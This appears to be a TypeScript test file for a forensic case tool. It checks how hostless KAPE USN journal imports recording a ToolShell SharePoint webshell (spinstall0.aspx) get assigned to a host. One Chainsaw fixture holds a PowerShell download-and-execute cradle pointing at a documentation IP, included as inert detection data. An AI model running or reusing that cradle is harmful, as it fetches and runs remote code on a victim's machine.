import { describe, it, expect } from "vitest";
import { mkdir, mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import request from "supertest";
import { CaseStore } from "../../src/storage/caseStore.js";
import { createApp, buildRuntimePipeline } from "../../src/server.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { ImportMetaStore } from "../../src/analysis/importMeta.js";
import { POLL_TIMEOUT_MS } from "../helpers/poll.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

// #3610: a KAPE USN CSV names no host. The ToolShell page it records is graded High, but with no host
// nothing that works per host can list it. The import now gives its rows the declared host, or the
// KAPE output folder's machine name when the case already knows that machine — never a name it has
// not seen.

const LAYOUTS =
  ".\\Program Files\\Common Files\\microsoft shared\\Web Server Extensions\\16\\TEMPLATE\\LAYOUTS";
const USN_CSV = [
  "Name,Extension,EntryNumber,ParentPath,UpdateReasons,UpdateTimestamp",
  `spinstall0.aspx,.aspx,5,${LAYOUTS},FileCreate,2025-07-18 18:06:41`,
].join("\n");

// Grading is #3603's (tagsYamlSharePointLayouts.test.ts); this app runs no tagger, so the row stays
// as imported and only its host is under test here.
// A bare Chainsaw row from SP-01: how the case comes to know the machine before KAPE arrives.
const CHAINSAW_SP01 = JSON.stringify([
  {
    EventTime: "2025-07-18T18:00:00Z",
    Detection: "Malicious PowerShell Keywords",
    Severity: "high",
    "Rule Group": "Sigma",
    Computer: "SP-01",
    Channel: "Microsoft-Windows-PowerShell/Operational",
    EventID: 4104,
    SystemData: {
      Computer: "SP-01",
      EventID: 4104,
      TimeCreated_attributes: { SystemTime: "2025-07-18T18:00:00Z" },
    },
    EventData: { ScriptBlockText: "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')" },
  },
]);

async function makeApp() {
  const root = await mkdtemp(join(tmpdir(), "dfir-kape-host-"));
  const store = new CaseStore(root);
  const stateStore = new StateStore(store);
  const pipeline = buildRuntimePipeline({
    provider: undefined,
    synthesisProvider: undefined,
    stateStore,
    store,
    imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
  });
  const app = createApp(store, { pipeline, stateStore, importMetaStore: new ImportMetaStore(store) });
  await request(app).post("/cases").send({ caseId: "c1", name: "n", investigator: "i", aiProvider: null });
  return { app, stateStore };
}

async function toolshellRow(stateStore: StateStore): Promise<ForensicEvent> {
  const deadline = Date.now() + POLL_TIMEOUT_MS;
  while (Date.now() < deadline) {
    const state = await stateStore.load("c1");
    const row = state.forensicTimeline.find((e) => e.path?.toLowerCase().endsWith("spinstall0.aspx"));
    if (row) return row;
    await new Promise((r) => setTimeout(r, 50));
  }
  throw new Error("the ToolShell row never reached the forensic timeline");
}

async function knowSp01(app: Parameters<typeof request>[0], stateStore: StateStore): Promise<void> {
  const res = await request(app)
    .post("/cases/c1/import")
    .send({ filename: "chainsaw.json", text: CHAINSAW_SP01 });
  expect(res.status).toBe(202);
  const deadline = Date.now() + POLL_TIMEOUT_MS;
  while (Date.now() < deadline) {
    if ((await stateStore.load("c1")).forensicTimeline.some((e) => e.asset === "SP-01")) return;
    await new Promise((r) => setTimeout(r, 50));
  }
  throw new Error("SP-01 never reached the case");
}

describe("KAPE imports carry a host (#3610)", { timeout: POLL_TIMEOUT_MS * 3 }, () => {
  it("lands a hostless USN row on the host declared for the import, and says so", async () => {
    const { app, stateStore } = await makeApp();
    const res = await request(app)
      .post("/cases/c1/import")
      .send({ filename: "20250720_MFTECmd_$J_Output.csv", text: USN_CSV, assetHost: "SP-01" });
    expect(res.status, JSON.stringify(res.body)).toBe(202);
    const row = await toolshellRow(stateStore);
    expect(row.asset).toBe("SP-01");
    expect(row.description).toContain("[host source: SP-01 declared for this import]");
  });

  it("the dashboard's upload route lands it on the host the analyst answered", async () => {
    const { app, stateStore } = await makeApp();
    const res = await request(app)
      .post("/cases/c1/import-upload?filename=20250720_MFTECmd_%24J_Output.csv&assetHost=SP-01")
      .set("content-type", "application/octet-stream")
      .send(Buffer.from(USN_CSV));
    expect(res.status, JSON.stringify(res.body)).toBe(202);
    expect((await toolshellRow(stateStore)).asset).toBe("SP-01");
  });

  it("takes the KAPE folder's machine name when the case already knows that machine", async () => {
    const { app, stateStore } = await makeApp();
    const root = await mkdtemp(join(tmpdir(), "dfir-kape-evidence-")); // outside case storage
    await knowSp01(app, stateStore);
    const dir = join(root, "mout", "sp-01", "FileSystem");
    await mkdir(dir, { recursive: true });
    const path = join(dir, "20250720_MFTECmd_$J_Output.csv");
    await writeFile(path, USN_CSV);
    const res = await request(app).post("/cases/c1/import-file").send({ path });
    expect(res.status, JSON.stringify(res.body)).toBe(202);
    const row = await toolshellRow(stateStore);
    expect(row.asset).toBe("SP-01"); // the case's own spelling
    expect(row.description).toContain("from the KAPE output folder name");
  });

  // Codex review: the folder host comes only from a path the server opened, never a body field.
  it("ignores a path in an inline import's body — that file was never read from there", async () => {
    const { app, stateStore } = await makeApp();
    await knowSp01(app, stateStore);
    const res = await request(app).post("/cases/c1/import").send({
      filename: "20250720_MFTECmd_$J_Output.csv",
      text: USN_CSV,
      path: "/evidence/mout/SP-01/FileSystem/20250720_MFTECmd_$J_Output.csv",
    });
    expect(res.status, JSON.stringify(res.body)).toBe(202);
    expect((await toolshellRow(stateStore)).asset ?? "").toBe("");
  });

  it("the same file from the matched folder, then with the host declared, stays one row", async () => {
    const { app, stateStore } = await makeApp();
    await knowSp01(app, stateStore);
    const root = await mkdtemp(join(tmpdir(), "dfir-kape-evidence-"));
    const dir = join(root, "mout", "SP-01", "FileSystem");
    await mkdir(dir, { recursive: true });
    const path = join(dir, "20250720_MFTECmd_$J_Output.csv");
    await writeFile(path, USN_CSV);
    expect((await request(app).post("/cases/c1/import-file").send({ path })).status).toBe(202);
    await toolshellRow(stateStore);
    const again = { filename: "x_$J_Output.csv", text: USN_CSV, assetHost: "SP-01" };
    expect((await request(app).post("/cases/c1/import").send(again)).status).toBe(202);
    await new Promise((r) => setTimeout(r, 1500)); // let the second import settle
    const rows = (await stateStore.load("c1")).forensicTimeline.filter((e) =>
      e.path?.endsWith("spinstall0.aspx"),
    );
    expect(rows.map((e) => e.asset)).toEqual(["SP-01"]);
  });

  it("leaves the rows hostless when the folder names a machine the case has never seen", async () => {
    const { app, stateStore } = await makeApp();
    const root = await mkdtemp(join(tmpdir(), "dfir-kape-evidence-")); // outside case storage
    await knowSp01(app, stateStore);
    const dir = join(root, "mout", "KAPE-WS", "FileSystem");
    await mkdir(dir, { recursive: true });
    const path = join(dir, "20250720_MFTECmd_$J_Output.csv");
    await writeFile(path, USN_CSV);
    expect((await request(app).post("/cases/c1/import-file").send({ path })).status).toBe(202);
    const row = await toolshellRow(stateStore);
    expect(row.asset ?? "").toBe("");
    expect(row.description).not.toContain("[host source:");
  });

  // The fix for an existing case: re-import with the host. The placed row is added beside the old
  // hostless one (its host makes it a different row); undoing the first import removes the old one.
  it("a re-import with a host adds the placed row beside the earlier hostless one", async () => {
    const { app, stateStore } = await makeApp();
    await request(app).post("/cases/c1/import").send({ filename: "a_$J_Output.csv", text: USN_CSV });
    await toolshellRow(stateStore);
    const again = { filename: "b_$J_Output.csv", text: USN_CSV, assetHost: "SP-01" };
    expect((await request(app).post("/cases/c1/import").send(again)).status).toBe(202);
    const deadline = Date.now() + POLL_TIMEOUT_MS;
    let hosts: string[] = [];
    while (Date.now() < deadline) {
      const rows = (await stateStore.load("c1")).forensicTimeline.filter((e) =>
        e.path?.endsWith("spinstall0.aspx"),
      );
      hosts = rows.map((e) => e.asset ?? "").sort();
      if (hosts.length === 2) break;
      await new Promise((r) => setTimeout(r, 50));
    }
    expect(hosts).toEqual(["", "SP-01"]);
  });
});
